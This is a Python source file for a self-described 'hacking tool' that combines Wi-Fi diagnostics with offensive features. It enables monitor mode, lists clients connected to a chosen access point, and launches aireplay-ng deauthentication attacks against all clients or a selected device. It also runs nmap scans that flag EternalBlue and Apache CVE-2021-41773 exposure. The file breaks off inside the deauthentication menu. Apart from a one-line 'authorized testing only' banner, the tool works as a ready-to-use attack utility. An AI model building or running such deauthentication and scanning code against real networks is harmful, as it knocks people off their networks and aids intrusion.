#!/usr/bin/env python3
import os
import re
import sys
import time
import tempfile
import subprocess
from datetime import datetime
from pathlib import Path
from typing import List, Dict, Optional, Tuple

# =========================
# Enhanced Color Scheme (Wifite-style)
# =========================
class C:
    HEADER    = '\033[95m'
    BLUE      = '\033[94m'
    CYAN      = '\033[96m'
    GREEN     = '\033[92m'
    ORANGE    = '\033[93m'
    RED       = '\033[91m'
    BOLD      = '\033[1m'
    UNDERLINE = '\033[4m'
    DIM       = '\033[2m'
    R         = '\033[0m'
    # Wifite-like status colors
    GOOD      = '\033[92m✓\033[0m'
    WARNING   = '\033[93m!\033[0m'
    BAD       = '\033[91m✗\033[0m'
    INFO      = '\033[94mℹ\033[0m'

def clear():
    os.system('clear' if os.name == 'posix' else 'cls')

def banner():
    print(f"""{C.ORANGE}
 ██╗  ██╗ █████╗ ██████╗ ███████╗███████╗███╗   ███╗     █████╗ ██╗██████╗ 
 ██║ ██╔╝██╔══██╗██╔══██╗██╔════╝██╔════╝████╗ ████║    ██╔══██╗██║██╔══██╗
 █████╔╝ ███████║██████╔╝█████╗  █████╗  ██╔████╔██║    ███████║██║██████╔╝
 ██╔═██╗ ██╔══██║██╔══██╗██╔══╝  ██╔══╝  ██║╚██╔╝██║    ██╔══██║██║██╔══██╗
 ██║  ██╗██║  ██║██║  ██║███████╗███████╗██║ ╚═╝ ██║    ██║  ██║██║██║  ██║
 ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚══════╝╚═╝     ╚═╝    ╚═╝  ╚═╝╚═╝╚═╝  ╚═╝
{C.R}""")
    print(f"{C.GREEN}✓ WELCOME TO KAREEM AIR PENETRATION SUITE{C.R}")
    print(f"{C.GREEN}✓ Use Responsibly For Authorized Testing Only{C.R}")
    print(f"{C.DIM}✓ Crafted with {C.ORANGE}> {C.GREEN} by Kareem Abdelmuttalib{C.R}\n")

def pulse(txt="Loading"):
    animation = "⣾⣽⣻⢿⡿⣟⣯⣷"
    for i in range(12):
        sys.stdout.write(f"\r{C.ORANGE}{animation[i % len(animation)]} {txt}{C.R}   ")
        sys.stdout.flush()
        time.sleep(0.1)
    print()

def run(cmd: List[str]) -> str:
    try:
        out = subprocess.run(cmd, capture_output=True, text=True, check=False)
        return out.stdout.strip()
    except Exception:
        return ""

def which(bin_name: str) -> bool:
    return subprocess.run(['which', bin_name], capture_output=True).returncode == 0

def require_tools(tools: List[str]) -> bool:
    clear()
    banner()
    print(f"{C.ORANGE}Checking system requirements...{C.R}\n")
    ok = True
    for t in tools:
        if which(t): print(f"{C.GOOD} {t}")
        else:        print(f"{C.BAD} {t} (missing)"); ok=False
    if not ok:
        print(f"\n{C.RED}Some tools are missing.{C.R}")
        print(f"{C.BLUE}Install them (e.g., on Debian/Ubuntu): sudo apt-get install network-manager iw nmap aircrack-ng{C.R}")
    else:
        print(f"\n{C.GREEN}All requirements satisfied.{C.R}")
    input(f"{C.DIM}Press Enter to continue...{C.R}")
    return ok

# =========================
# WiFi Diagnostics + Security
# =========================
class WifiDiag:
    def __init__(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="kareem_air_diag_"))
        self.ts  = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
        self.monitor_mode = False
        self.selected_network = None
        self.deauth_process = None

    def interfaces(self) -> List[str]:
        text = run(["iw", "dev"])
        return re.findall(r"Interface\s+(\S+)", text) if text else []

    def active_wifi_device(self) -> Optional[str]:
        out = run(["nmcli", "-t", "-f", "DEVICE,TYPE,STATE", "device"])
        for line in out.splitlines():
            parts = line.split(":")
            if len(parts)>=3 and parts[1]=="wifi" and parts[2]=="connected":
                return parts[0]
        return None

    def current(self) -> Dict[str,str]:
        info={}
        dev = self.active_wifi_device()
        if not dev: return info
        info["device"]=dev
        # Current SSID/channel/signal/security
        lst = run(["nmcli", "-f", "IN-USE,SSID,CHAN,SIGNAL,SECURITY", "device", "wifi", "list"])
        for row in lst.splitlines():
            if row.startswith("*"):
                cols = re.split(r"\s{2,}", row.replace("*","",1).strip())
                if len(cols)>=4:
                    info["ssid"]=cols[0]; info["channel"]=cols[1]; info["signal"]=cols[2]; info["security"]=cols[3] if len(cols)>3 else "?"
                break
        # IP
        ip = run(["nmcli", "-t", "-f", "IP4.ADDRESS", "device", "show", dev])
        info["ip"] = ip.replace("IP4.ADDRESS[1]:","").strip() if ip else ""
        # Link rate via iw
        link = run(["iw", "dev", dev, "link"])
        mrate = re.search(r"tx bitrate:\s*([0-9.]+\s*\S+)", link)
        msig  = re.search(r"signal:\s*(-?\d+)\s*dBm", link)
        info["bitrate"]= mrate.group(1) if mrate else ""
        info["signal_dbm"]= msig.group(1) if msig else ""
        return info

    def scan(self) -> List[Dict[str,str]]:
        if self.monitor_mode:
            return self._monitor_scan()
        else:
            return self._passive_scan()

    def _passive_scan(self) -> List[Dict[str,str]]:
        _ = run(["nmcli", "device", "wifi", "rescan"])
        table = run(["nmcli", "-f", "SSID,BSSID,CHAN,FREQ,SIGNAL,SECURITY,BARS", "device", "wifi", "list"])
        lines = [l for l in table.splitlines() if l.strip()]
        if len(lines)<=1: return []
        nets=[]
        for row in lines[1:]:
            cols = re.split(r"\s{2,}", row.strip())
            while len(cols)<7: cols.append("")
            ssid,bssid,chan,freq,signal,sec,bars = cols[:7]
            nets.append({"ssid":ssid,"bssid":bssid,"channel":chan,"freq":freq,"signal":signal,"security":sec,"bars":bars})
        return nets

    def _monitor_scan(self) -> List[Dict[str,str]]:
        """Active scan using airodump-ng in monitor mode"""
        if not self.monitor_mode:
            return []
            
        scan_file = self.tmp / "monitor_scan"
        cmd = [
            "airodump-ng",
            "-w", str(scan_file),
            "--output-format", "csv",
            "--write-interval", "1",
            "--berlin", "5",
            next((iface for iface in self.interfaces() if "mon" in iface), "")
        ]
        
        try:
            process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            time.sleep(5)
            process.terminate()
            
            csv_file = f"{scan_file}-01.csv"
            if not Path(csv_file).exists():
                return []
                
            return self._parse_monitor_scan(csv_file)
        except Exception:
            return []

    def _parse_monitor_scan(self, csv_file: str) -> List[Dict[str,str]]:
        nets = []
        try:
            with open(csv_file, "r", errors="ignore") as f:
                lines = f.readlines()

            for line in lines:
                if "BSSID" in line or not line.strip():
                    continue
                parts = re.split(r'\s*,\s*', line.strip())
                if len(parts) >= 14:
                    bssid = parts[0]
                    channel = parts[3]
                    encryption = parts[5]
                    essid = parts[13].strip()
                    if essid:
                        nets.append({
                            'ssid': essid,
                            'bssid': bssid,
                            'channel': channel,
                            'security': encryption,
                            'signal': parts[8] if len(parts) > 8 else "N/A"
                        })
        except Exception:
            pass
        return nets

    def enable_monitor_mode(self) -> bool:
        """Enable monitor mode on WiFi interface"""
        if self.monitor_mode:
            return True
            
        iface = self.active_wifi_device() or next((i for i in self.interfaces() if i.startswith('wlan')), None)
        if not iface:
            return False
            
        try:
            run(["sudo", "systemctl", "stop", "NetworkManager"])
            run(["sudo", "airmon-ng", "check", "kill"])
            run(["sudo", "airmon-ng", "start", iface])
            self.monitor_mode = True
            return True
        except Exception:
            return False

    def disable_monitor_mode(self) -> bool:
        """Disable monitor mode and restore normal operation"""
        if not self.monitor_mode:
            return True
            
        mon_iface = next((i for i in self.interfaces() if "mon" in i), None)
        if not mon_iface:
            return False
            
        try:
            run(["sudo", "airmon-ng", "stop", mon_iface])
            run(["sudo", "systemctl", "start", "NetworkManager"])
            self.monitor_mode = False
            return True
        except Exception:
            return False

    def get_connected_devices(self, bssid: str) -> List[Dict[str, str]]:
        """Get list of connected devices for a specific BSSID"""
        if not self.monitor_mode:
            if not self.enable_monitor_mode():
                return []

        scan_file = self.tmp / "client_scan"
        mon_iface = next((i for i in self.interfaces() if "mon" in i), None)
        if not mon_iface:
            return []

        cmd = [
            "airodump-ng",
            "--bssid", bssid,
            "-w", str(scan_file),
            "--output-format", "csv",
            mon_iface
        ]

        try:
            process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            time.sleep(5)
            process.terminate()

            csv_file = f"{scan_file}-01.csv"
            if not Path(csv_file).exists():
                return []

            clients = []
            with open(csv_file, "r", errors="ignore") as f:
                for line in f:
                    if "Station MAC" in line:
                        continue
                    parts = re.split(r'\s*,\s*', line.strip())
                    if len(parts) >= 6 and parts[0] and not parts[0].startswith('BSSID'):
                        clients.append({
                            'mac': parts[0],
                            'power': parts[3],
                            'packets': parts[4]
                        })
            return clients
        except Exception:
            return []

    def start_deauth(self, bssid: str, client_mac: str = None, count: int = 10) -> bool:
        """Start deauthentication attack"""
        try:
            # Ensure monitor mode is active
            if not self.monitor_mode and not self.enable_monitor_mode():
                print(f"{C.RED}Failed to enable monitor mode{C.R}")
                return False

            # Find monitor interface
            mon_iface = self._get_monitor_interface()
            if not mon_iface:
                print(f"{C.RED}No monitor interface found{C.R}")
                return False

            # Lock to target channel
            channel = self._get_bssid_channel(bssid)
            if channel:
                run(["sudo", "iwconfig", mon_iface, "channel", channel])

            # Build command
            cmd = [
                "sudo", "aireplay-ng",
                "--deauth", str(count),
                "-a", bssid,
                "--ignore-negative-one",
                mon_iface
            ]
        
            if client_mac:
                cmd[5:5] = ["-c", client_mac]  # Insert at correct position

            print(f"{C.ORANGE}Starting deauth attack on {bssid}...{C.R}")
        
            # Start process
            self.deauth_process = subprocess.Popen(
                cmd,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.PIPE,
                stdin=subprocess.DEVNULL,
                preexec_fn=os.setsid
            )
        
            # Verify it's running
            time.sleep(2)
            if self.deauth_process.poll() is not None:
                error = self.deauth_process.stderr.read().decode().strip()
                print(f"{C.RED}Failed: {error or 'Unknown error'}{C.R}")
                return False
            
            print(f"{C.GREEN}Attack running (PID: {self.deauth_process.pid}){C.R}")
            return True
        
        except Exception as e:
            print(f"{C.RED}Error: {str(e)}{C.R}")
            return False

    def _get_monitor_interface(self) -> Optional[str]:
        """Find the first available monitor interface"""
        for iface in self.interfaces():
            if "mon" in iface.lower() or self._is_monitor_mode(iface):
                return iface
        return None

    def _is_monitor_mode(self, interface: str) -> bool:
        """Check if interface is in monitor mode"""
        try:
            iw_output = run(["iwconfig", interface])
            return "Mode:Monitor" in iw_output
        except Exception:
            return False

    def _get_bssid_channel(self, bssid: str) -> Optional[str]:
        """Get channel for a specific BSSID"""
        nets = self.scan()
        for net in nets:
            if net.get('bssid', '').lower() == bssid.lower():
                return net.get('channel')
        return None

    def stop_deauth(self) -> bool:
        """Stop deauthentication attack"""
        if self.deauth_process:
            try:
                self.deauth_process.terminate()
                self.deauth_process.wait(timeout=3)
                self.deauth_process = None
                print(f"{C.GREEN}Deauthentication stopped successfully{C.R}")
                return True
            except Exception as e:
                print(f"{C.RED}Error stopping deauth: {str(e)}{C.R}")
                return False
        return True

    def port_scan(self, target_ip: str = None) -> Tuple[Dict, List[Dict]]:
        """Perform nmap port scan on target IP or local network"""
        if not target_ip:
            # Auto-detect network range
            dev = self.active_wifi_device()
            if not dev:
                return {}, []
                
            ip_output = run(["ip", "addr", "show", dev])
            ip_match = re.search(r'inet (\d+\.\d+\.\d+)\.\d+', ip_output)
            if ip_match:
                target_ip = f"{ip_match.group(1)}.1-254"
            else:
                target_ip = "192.168.1.1-254"

        print(f"{C.ORANGE}Scanning {target_ip}...{C.R}")
        
        try:
            # First discover active hosts
            ping_scan = run(["nmap", "-sn", target_ip])
            active_hosts = re.findall(r"Nmap scan report for (\d+\.\d+\.\d+\.\d+)", ping_scan)
            
            if not active_hosts:
                return {}, []
                
            # Let user select target
            print(f"\n{C.BOLD}Active Hosts:{C.R}")
            for i, host in enumerate(active_hosts, 1):
                print(f"{i}. {host}")
                
            try:
                choice = int(input(f"\nSelect host (1-{len(active_hosts)}): ")) - 1
                if 0 <= choice < len(active_hosts):
                    target_ip = active_hosts[choice]
                else:
                    return {}, []
            except ValueError:
                return {}, []
                
            # Perform detailed scan
            print(f"{C.ORANGE}Scanning {target_ip}...{C.R}")
            scan_result = run(["nmap", "-sV", "-T4", "--open", target_ip])
            
            # Parse results
            host_info = {"ip": target_ip, "os": "Unknown", "ports": []}
            vulnerabilities = []
            
            current_port = None
            for line in scan_result.split('\n'):
                if "/tcp" in line or "/udp" in line:
                    port_info = re.split(r'\s+', line.strip())
                    if len(port_info) >= 3:
                        port = port_info[0]
                        state = port_info[1]
                        service = port_info[2]
                        version = " ".join(port_info[3:]) if len(port_info) > 3 else ""
                        
                        risk = self._assess_port_risk(port, service)
                        host_info["ports"].append({
                            "port": port,
                            "state": state,
                            "service": service,
                            "version": version,
                            "risk": risk
                        })
                        
                        # Check for vulnerabilities
                        vuln = self._check_vulnerability(port, service, version)
                        if vuln:
                            vulnerabilities.append(vuln)
                
                elif "Service Info:" in line:
                    host_info["os"] = line.split("Service Info:")[1].strip()
                elif "Running:" in line:
                    host_info["os"] = line.split("Running:")[1].strip()
            
            return host_info, vulnerabilities
            
        except Exception:
            return {}, []

    def _assess_port_risk(self, port: str, service: str) -> str:
        """Determine risk level of open port"""
        port_num = port.split('/')[0]
        high_risk = {
            "21": "FTP (Potential anonymous login)",
            "22": "SSH (Brute-force vulnerable)",
            "23": "Telnet (Unencrypted)",
            "80": "HTTP (Web vulnerabilities)",
            "443": "HTTPS (Web vulnerabilities)",
            "445": "SMB (EternalBlue potential)",
            "3389": "RDP (Brute-force vulnerable)"
        }
        
        medium_risk = {
            "25": "SMTP (Email server)",
            "110": "POP3 (Email server)",
            "143": "IMAP (Email server)",
            "3306": "MySQL Database",
            "5432": "PostgreSQL Database"
        }
        
        if port_num in high_risk:
            return f"{C.RED}High: {high_risk[port_num]}{C.R}"
        elif port_num in medium_risk:
            return f"{C.ORANGE}Medium: {medium_risk[port_num]}{C.R}"
        else:
            return f"{C.GREEN}Low: Standard service{C.R}"

    def _check_vulnerability(self, port: str, service: str, version: str) -> Optional[str]:
        """Check for known vulnerabilities"""
        port_num = port.split('/')[0]
        service = service.lower()
        version = version.lower()
        
        if port_num == "21" and "anonymous" in version:
            return "FTP Anonymous login enabled"
        
        if port_num == "22" and "openssh" in version and ("7.4" in version or "7.3" in version):
            return f"Outdated OpenSSH version ({version}) with known vulnerabilities"
        
        if port_num == "445" and "microsoft" in version:
            return "SMB port open on Windows system (potential EternalBlue vulnerability)"
        
        if port_num in ["80", "443"] and "apache" in version and "2.4.49" in version:
            return "Apache 2.4.49 with path traversal vulnerability (CVE-2021-41773)"
            
        return None

    def export_txt(self, current: Dict[str,str], nets: List[Dict[str,str]]) -> Path:
        path = self.tmp / f"wifi_report_{self.ts}.txt"
        with path.open("w", encoding="utf-8") as f:
            f.write("KAREEM AIR — Wi-Fi Health Report\n")
            f.write(f"Generated: {datetime.now().isoformat()}\n\n")
            f.write("Current Connection\n")
            f.write("------------------\n")
            if current:
                for k in ["device","ssid","channel","signal","signal_dbm","security","ip","bitrate"]:
                    if current.get(k): f.write(f"{k:12}: {current[k]}\n")
            else:
                f.write("No active Wi-Fi connection.\n")
            f.write("\nVisible Networks\n")
            f.write("----------------\n")
            if not nets: f.write("No networks found.\n")
            else:
                for n in nets:
                    f.write(f"{n['ssid'] or '<hidden>'} | {n['bssid']} | Ch {n['channel']:<3} | {n['freq']:<6} | Sig {n['signal']:<3} | {n['security']} | {n['bars']}\n")
        return path

    def export_csv(self, nets: List[Dict[str,str]]) -> Path:
        path = self.tmp / f"wifi_scan_{self.ts}.csv"
        with path.open("w", encoding="utf-8") as f:
            f.write("ssid,bssid,channel,freq,signal,security,bars\n")
            for n in nets:
                row = ",".join([n.get("ssid","").replace(","," "), n.get("bssid",""), n.get("channel",""),
                                n.get("freq",""), n.get("signal",""), n.get("security",""), n.get("bars","")])
                f.write(row + "\n")
        return path

# ---------- Enhanced UI helpers ----------
def print_current(cur: Dict[str,str]):
    print(f"{C.BOLD}{C.BLUE}Current Wi-Fi Connection{C.R}")
    if not cur:
        print(f"{C.RED}- No active connection.{C.R}\n"); return
    print(f"{C.BLUE}- Device:   {C.R}{cur.get('device','')}")
    print(f"{C.BLUE}- SSID:     {C.R}{cur.get('ssid','')}")
    print(f"{C.BLUE}- Channel:  {C.R}{cur.get('channel','')}")
    sig_pct = cur.get('signal','')
    sig_dbm = cur.get('signal_dbm','')
    if sig_dbm: print(f"{C.BLUE}- Signal:   {C.R}{sig_pct}%  ({sig_dbm} dBm)")
    else:       print(f"{C.BLUE}- Signal:   {C.R}{sig_pct}%")
    print(f"{C.BLUE}- Security: {C.R}{cur.get('security','')}")
    print(f"{C.BLUE}- IP:       {C.R}{cur.get('ip','')}")
    print(f"{C.BLUE}- Bitrate:  {C.R}{cur.get('bitrate','')}\n")
    audit_security(cur.get('security',''))

def audit_security(sec: str):
    s = (sec or "").upper()
    if not s or s == "--":
        print(f"{C.RED}Security warning:{C.R} Network appears OPEN (no encryption).")
    elif "WEP" in s:
        print(f"{C.RED}Security warning:{C.R} WEP detected. Consider WPA2/WPA3.")
    elif "WPA3" in s:
        print(f"{C.GREEN}Good:{C.R} WPA3 in use.")
    elif "WPA2" in s or "WPA " in s:
        print(f"{C.ORANGE}OK:{C.R} WPA/WPA2 detected. Prefer WPA3 if supported.")
    print()

def print_networks(nets: List[Dict[str,str]]):
    print(f"{C.BOLD}{C.BLUE}Nearby Networks (passive scan){C.R}")
    if not nets:
        print(f"{C.RED}- No networks detected.{C.R}\n"); return
    
    # Table header with colored titles
    header = f"{C.BLUE}SSID{' '*26} CH  FREQ   SIG  SECURITY{' '*8} BARS{C.R}"
    divider = f"{C.DIM}—"*70 + f"{C.R}"
    
    print(header)
    print(divider)
    
    for n in nets:
        ssid = (n['ssid'] or "<hidden>")[:28]
        security = n['security'][:15] if n['security'] else "Open"
        
        # Color coding based on security type
        if "WPA3" in security:
            sec_color = C.GREEN
        elif "WPA2" in security or "WPA" in security:
            sec_color = C.ORANGE
        elif "WEP" in security:
            sec_color = C.RED
        else:
            sec_color = C.RED
            
        print(f"{ssid:<28}  {n['channel']:<3} {n['freq']:<6} {n['signal']:<4} {sec_color}{security:<15}{C.R} {n['bars']}")
    
    print()
    channel_recommend(nets)

def print_connected_devices(devices: List[Dict[str, str]], bssid: str):
    print(f"\n{C.BOLD}{C.BLUE}Connected Devices to {bssid}{C.R}")
    if not devices:
        print(f"{C.RED}- No connected devices detected.{C.R}")
        return
    
    header = f"{C.BLUE}MAC Address{' '*18} Power    Packets{C.R}"
    divider = f"{C.DIM}—"*65 + f"{C.R}"
    
    print(header)
    print(divider)
    
    for device in devices:
        power = int(device['power']) if device['power'].lstrip('-').isdigit() else 0
        if power > -50:
            power_color = C.GREEN
        elif power > -70:
            power_color = C.ORANGE
        else:
            power_color = C.RED
            
        print(f"{device['mac']:<20}  {power_color}{device['power']:<8}{C.R} {device['packets']}")

def channel_recommend(nets: List[Dict[str,str]]):
    counts = {"1":0,"6":0,"11":0}
    for n in nets:
        try:
            ch = n.get("channel","").strip()
            freq = n.get("freq","")
            if freq and "2.4" in freq:
                if ch in counts: counts[ch]+=1
        except Exception:
            pass
    if sum(counts.values())==0: return
    
    best = min(counts, key=counts.get)
    advice = f"{C.BOLD}{C.BLUE}Channel advice (2.4GHz):{C.R} try channel {best} "
    advice += f"(APs per ch → 1:{C.GREEN if counts['1']==min(counts.values()) else C.RED}{counts['1']}{C.R}  "
    advice += f"6:{C.GREEN if counts['6']==min(counts.values()) else C.RED}{counts['6']}{C.R}  "
    advice += f"11:{C.GREEN if counts['11']==min(counts.values()) else C.RED}{counts['11']}{C.R})"
    print(advice + "\n")

def print_port_scan(host_info: Dict, vulnerabilities: List[str]):
    print(f"\n{C.BOLD}{C.BLUE}Scan Results for {host_info['ip']}{C.R}")
    print(f"{C.BLUE}OS: {host_info.get('os','Unknown')}{C.R}")
    
    print(f"\n{C.BOLD}Open Ports:{C.R}")
    for port in host_info.get("ports",[]):
        port_color = C.RED if "High" in port['risk'] else (C.ORANGE if "Medium" in port['risk'] else C.GREEN)
        print(f"{port_color}{port['port']:8}{C.R} {port['service']:15} {port['version']:30} {port['risk']}")
    
    if vulnerabilities:
        print(f"\n{C.RED}Potential Vulnerabilities:{C.R}")
        for vuln in vulnerabilities:
            print(f"- {vuln}")
    else:
        print(f"\n{C.GREEN}No obvious vulnerabilities detected.{C.R}")
    print()

def live_meter(dev: str):
    clear()
    banner()
    print(f"{C.BOLD}{C.BLUE}Live Signal & Rate — {dev}{C.R}  (Ctrl+C to stop)\n")
    try:
        while True:
            link = run(["iw", "dev", dev, "link"])
            m_sig = re.search(r"signal:\s*(-?\d+)\s*dBm", link)
            m_tx  = re.search(r"tx bitrate:\s*([0-9.]+\s*\S+)", link)
            sig = int(m_sig.group(1)) if m_sig else None
            rate = m_tx.group(1) if m_tx else "?"
            bar = meter(sig)
            sys.stdout.write(f"\r{C.BLUE}{bar}{C.R}  {sig if sig is not None else '?'} dBm   {rate}      ")
            sys.stdout.flush()
            time.sleep(0.7)
    except KeyboardInterrupt:
        print("\n")

def meter(dbm: Optional[int]) -> str:
    if dbm is None: return "[                    ]"
    clamped = max(-90, min(-40, dbm))
    frac = (clamped + 90) / 50.0
    blocks = int(round(frac * 20))
    return "[" + "█"*blocks + " "*(20-blocks) + "]"

# =========================
# Enhanced Main Menu
# =========================


def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def spinner(duration=1.0, message="Loading"):
    frames = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴"]
    end_time = time.time() + duration
    i = 0
    while time.time() < end_time:
        frame = frames[i % len(frames)]
        color = C.GREEN if i % 2 == 0 else C.ORANGE
        sys.stdout.write(f"\r{color}{frame} {message}... {C.R}")
        sys.stdout.flush()
        time.sleep(0.3)
        i += 1
    sys.stdout.write("\r" + " " * (len(message)+10) + "\r")

def main_menu():
    diag = WifiDiag()
    while True:
        clear()
        banner()
        print(f"{C.BOLD}{C.BLUE}Main Menu{C.R}")
        print(f"{C.BLUE}1.{C.R} Reconnaissance Operations")
        print(f"{C.BLUE}2.{C.R} Offensive Operations")
        print(f"{C.BLUE}3.{C.R} Export Reports")
        print(f"{C.BLUE}0.{C.R} Exit\n")
        main_choice = input(f"{C.BOLD}{C.ORANGE}> {C.R}").strip()

        if main_choice == "1":
            spinner(0.8, "Opening Recon Menu")
            recon_menu(diag)
        elif main_choice == "2":
            spinner(0.8, "Opening Offensive Menu")
            advanced_menu(diag)
        elif main_choice == "3":
            spinner(0.8, "Preparing Reports")
            export_menu(diag)
        elif main_choice == "0":
            spinner(1, "Exiting KAREEM AIR")
            clear()
            print(f"""{C.ORANGE}
 ██╗  ██╗ █████╗ ██████╗ ███████╗███████╗███╗   ███╗     █████╗ ██╗██████╗ 
 ██║ ██╔╝██╔══██╗██╔══██╗██╔════╝██╔════╝████╗ ████║    ██╔══██╗██║██╔══██╗
 █████╔╝ ███████║██████╔╝█████╗  █████╗  ██╔████╔██║    ███████║██║██████╔╝
 ██╔═██╗ ██╔══██║██╔══██╗██╔══╝  ██╔══╝  ██║╚██╔╝██║    ██╔══██║██║██╔══██╗
 ██║  ██╗██║  ██║██║  ██║███████╗███████╗██║ ╚═╝ ██║    ██║  ██║██║██║  ██║
 ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚══════╝╚═╝     ╚═╝    ╚═╝  ╚═╝╚═╝╚═╝  ╚═╝
{C.R}""")
            print(f"{C.ORANGE}✓ Thank you for using KAREEM AIR - Advanced Hacking Tool{C.R}")
            print(f"{C.DIM}✓ Crafted with {C.ORANGE}> {C.GREEN} by Kareem Abdelmuttalib{C.R}\n")
            
            # Countdown animation
            for i in range(3, 0, -1):
                spinner(0.6, f"Closing in {i}s")
            
            print(f"\n{C.GREEN}✓ Session terminated successfully{C.R}")
            if diag.deauth_process:
                diag.stop_deauth()
            if diag.monitor_mode:
                diag.disable_monitor_mode()
            sys.exit(0)
        else:
            print(f"{C.RED}Invalid option.{C.R}")
            time.sleep(0.8)


def recon_menu(diag):
    while True:
        clear()
        banner()
        print(f"{C.BOLD}{C.BLUE}Reconnaissance Operations{C.R}")
        print(f"{C.BLUE}1.{C.R} Show current connection")
        print(f"{C.BLUE}2.{C.R} Scan nearby networks")
        print(f"{C.BLUE}3.{C.R} Show Wi-Fi interfaces")
        print(f"{C.BLUE}4.{C.R} Live signal meter")
        print(f"{C.BLUE}5.{C.R} Port scan")
        print(f"{C.BLUE}0.{C.R} Back to main menu\n")
        choice = input(f"{C.BOLD}{C.ORANGE}> {C.R}").strip()

        if choice == "1":
            clear()
            banner()
            pulse("Loading connection details")
            cur = diag.current()
            print_current(cur)
            input(f"{C.DIM}Press Enter to continue...{C.R}")

        elif choice == "2":
            clear()
            banner()
            pulse("Scanning networks")
            nets = diag.scan()
            print_networks(nets)
            input(f"{C.DIM}Press Enter to continue...{C.R}")

        elif choice == "3":
            clear()
            banner()
            pulse("Checking interfaces")
            ifs = diag.interfaces()
            print(f"{C.BOLD}Wi-Fi Interfaces{C.R}")
            if not ifs: print(f"{C.RED}- No wireless interfaces found.{C.R}")
            else:
                for i,iface in enumerate(ifs,1):
                    print(f"{C.BLUE}- {iface}{C.R}")
            print()
            input(f"{C.DIM}Press Enter to continue...{C.R}")

        elif choice == "4":
            dev = diag.active_wifi_device()
            if not dev:
                print(f"{C.RED}No active Wi-Fi device connected.{C.R}")
                time.sleep(1.2)
            else:
                live_meter(dev)

        elif choice == "5":
            clear()
            banner()
            pulse("Scanning network")
            host, vulns = diag.port_scan()
            if host:
                print_port_scan(host, vulns)
            else:
                print(f"{C.RED}Port scan failed.{C.R}")
            input(f"{C.DIM}Press Enter to continue...{C.R}")

        elif choice == "0":
            break
        else:
            print(f"{C.RED}Invalid option.{C.R}")
            time.sleep(0.8)

def advanced_menu(diag):
    while True:
        clear()
        banner()
        print(f"{C.BOLD}{C.BLUE}Advanced Operations{C.R}")
        print(f"{C.BLUE}1.{C.R} Enable monitor mode")
        print(f"{C.BLUE}2.{C.R} Disable monitor mode")
        print(f"{C.BLUE}3.{C.R} View connected devices")
        print(f"{C.BLUE}4.{C.R} Deauthenticate devices")
        print(f"{C.BLUE}5.{C.R} Stop deauthentication")
        print(f"{C.BLUE}0.{C.R} Back to main menu\n")
        choice = input(f"{C.BOLD}{C.ORANGE}> {C.R}").strip()

        if choice == "1":
            pulse("Enabling monitor mode")
            if diag.enable_monitor_mode():
                print(f"{C.GREEN}Monitor mode enabled{C.R}")
            else:
                print(f"{C.RED}Failed to enable monitor mode{C.R}")
            time.sleep(1.5)
            
        elif choice == "2":
            pulse("Disabling monitor mode")
            if diag.disable_monitor_mode():
                print(f"{C.GREEN}Monitor mode disabled{C.R}")
            else:
                print(f"{C.RED}Failed to disable monitor mode{C.R}")
            time.sleep(1.5)
            
        elif choice == "3":
            clear()
            banner()
            pulse("Scanning networks")
            nets = diag.scan()
            if not nets:
                print(f"{C.RED}No networks found.{C.R}")
                time.sleep(1.5)
                continue
                
            print(f"{C.BOLD}Select a network:{C.R}\n")
            for i, net in enumerate(nets, 1):
                print(f"{i}. {net['ssid'] or '<hidden>'} ({net['bssid']})")
                
            try:
                choice = int(input(f"\n{C.ORANGE}Select network (1-{len(nets)}): {C.R}")) - 1
                if 0 <= choice < len(nets):
                    pulse("Finding connected devices")
                    devices = diag.get_connected_devices(nets[choice]['bssid'])
                    print_connected_devices(devices, nets[choice]['bssid'])
                    input(f"\n{C.DIM}Press Enter to continue...{C.R}")
                else:
                    print(f"{C.RED}Invalid selection.{C.R}")
                    time.sleep(1.5)
            except ValueError:
                print(f"{C.RED}Invalid input.{C.R}")
                time.sleep(1.5)
                
        elif choice == "4":
            clear()
            banner()
            pulse("Scanning networks")
            nets = diag.scan()
            if not nets:
                print(f"{C.RED}No networks found.{C.R}")
                time.sleep(1.5)
                continue
                
            print(f"{C.BOLD}Select a network:{C.R}\n")
            for i, net in enumerate(nets, 1):
                print(f"{i}. {net['ssid'] or '<hidden>'} ({net['bssid']})")
                
            try:
                choice = int(input(f"\n{C.ORANGE}Select network (1-{len(nets)}): {C.R}")) - 1
                if 0 <= choice < len(nets):
                    bssid = nets[choice]['bssid']
                    pulse("Finding connected devices")
                    devices = diag.get_connected_devices(bssid)
                    
                    if not devices:
                        print(f"{C.RED}No connected devices found.{C.R}")
                        time.sleep(1.5)
                        continue
                        
                    print_connected_devices(devices, bssid)
                    print(f"\n{C.BOLD}Deauthentication options:{C.R}")
                    print(f"{C.BLUE}1.{C.R} Deauthenticate all devices")
                    print(f"{C.BLUE}2.{C.R} Deauthenticate specific device")
                    print(f"{C.BLUE}3.{C.R} Cancel")
                    
                    deauth_choice = input(f"\n{C.BOLD}{C.ORANGE}> {C.R}").strip()
                    
                    if deauth_choice == "1":
                        count = input(f"{C.ORANGE}Enter number of deauth packets (default 10): {C.R}").strip()
                        count = int(count) if count.isdigit() else 10
                        pulse("Starting deauthentication")
                        if diag.start_deauth(bssid, None, count):
                            print(f"{C.GREEN}Deauthentication attack started{C.R}")
                        else:
                            print(f"{C.RED}Failed to start deauthentication{C.R}")
                        time.sleep(1.5)
                        
                    elif deauth_choice == "2":
                        print(f"\n{C.BOLD}Select a device:{C.R}")
                        for i, device in enumerate(devices, 1):
                            print(f"{i}. {device['mac']}")
                            
                        try:
                            device_choice = int(input(f"\n{C.ORANGE}Select device (1-{len(devices)}): {C.R}")) - 1
                            if 0 <= device_choice < len(devices):
                                count = input(f"{C.ORANGE}Enter number of deauth packets (default 10): {C.R}").strip()
                                count = int(count) if count.isdigit() else 10
                                pulse("Starting deauthentication")
                                if diag.start_deauth(bssid, devices[device_choice]['mac'], count):
                                    print(f"{C.GREEN}Deauthentication attack started{C.R}")
                                else:
                                    print(f"{C.RED}Failed to start deauthentication{C.R}")
                            else:
